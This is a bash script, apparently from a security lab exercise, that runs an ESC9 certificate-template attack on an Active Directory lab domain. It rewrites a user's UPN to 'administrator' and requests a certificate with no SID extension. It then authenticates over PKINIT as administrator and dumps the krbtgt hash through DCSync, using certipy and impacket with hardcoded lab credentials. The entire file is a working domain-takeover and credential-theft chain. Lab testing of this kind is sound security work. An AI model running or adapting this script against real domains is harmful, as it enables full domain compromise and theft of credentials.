#!/usr/bin/env bash
# esc9-run.sh - Wave 3 block 5, ESC9 on the unpatched DC (587):
# alice (GenericWrite on bob) rewrites bob's UPN to "administrator", bob enrols in
# ESC9-NoSecExt (no SID extension), UPN restored, certificate used for PKINIT.
# Invoked from WSL via ssh. Writes nothing outside /home/labuser/h19/esc9.
set -u
export PATH=$HOME/.local/bin:$PATH
W=/home/labuser/h19/esc9; mkdir -p "$W"; cd "$W" || exit 1
DC=10.0.0.10; NS=10.0.0.10; TARGET=ca01.lab.local
ALICE=( -u alice@lab.local -p 'P@ssw0rd-alice' -dc-ip $DC -ns $NS )
say() { printf '\n[%s] ==== %s ====\n' "$(date +%H:%M:%S)" "$*"; }

say "0. enumeration as alice: ESC9 line and template flags"
certipy find "${ALICE[@]}" -stdout -vulnerable 2>&1 | grep -E "ESC9|NoSecurityExtension|Template Name|Certificate Name Flag" | head -12

say "1. bob before"
certipy account "${ALICE[@]}" -user bob read 2>&1 | tail -8

say "2. alice sets bob's UPN to 'administrator' (GenericWrite)"
certipy account "${ALICE[@]}" -user bob -upn administrator update 2>&1 | tail -5

say "3. request ESC9-NoSecExt as bob (his own credentials)"
certipy req -u bob@lab.local -p 'P@ssw0rd-bob' -dc-ip $DC -ns $NS -target $TARGET \
  -ca LAB-CA01-CA -template ESC9-NoSecExt -out esc9-administrator 2>&1 | tail -12

say "4. restore bob's UPN"
certipy account "${ALICE[@]}" -user bob -upn 'bob@lab.local' update 2>&1 | tail -3
certipy account "${ALICE[@]}" -user bob read 2>&1 | tail -4

say "5. issued certificate contents (no SID extension expected)"
openssl pkcs12 -in esc9-administrator.pfx -passin pass: -nokeys -legacy 2>/dev/null \
  | openssl x509 -noout -subject -issuer -serial 2>&1
openssl pkcs12 -in esc9-administrator.pfx -passin pass: -nokeys -legacy 2>/dev/null \
  | openssl x509 -noout -text 2>/dev/null | sed -n '/X509v3 extensions/,/Signature Algorithm/p' | head -25

say "6. authenticate"
KRB5CCNAME=$W/administrator.ccache certipy auth -pfx esc9-administrator.pfx -dc-ip $DC -ns $NS -domain lab.local 2>&1 | tail -12

say "7. proof of privilege: DCSync krbtgt with the obtained TGT"
KRB5CCNAME=$W/administrator.ccache impacket-secretsdump -k -no-pass -just-dc-user krbtgt \
  -dc-ip $DC 'lab.local/administrator@dc01.lab.local' 2>&1 | tail -8
echo "RESULT: ESC9_RUN_DONE"
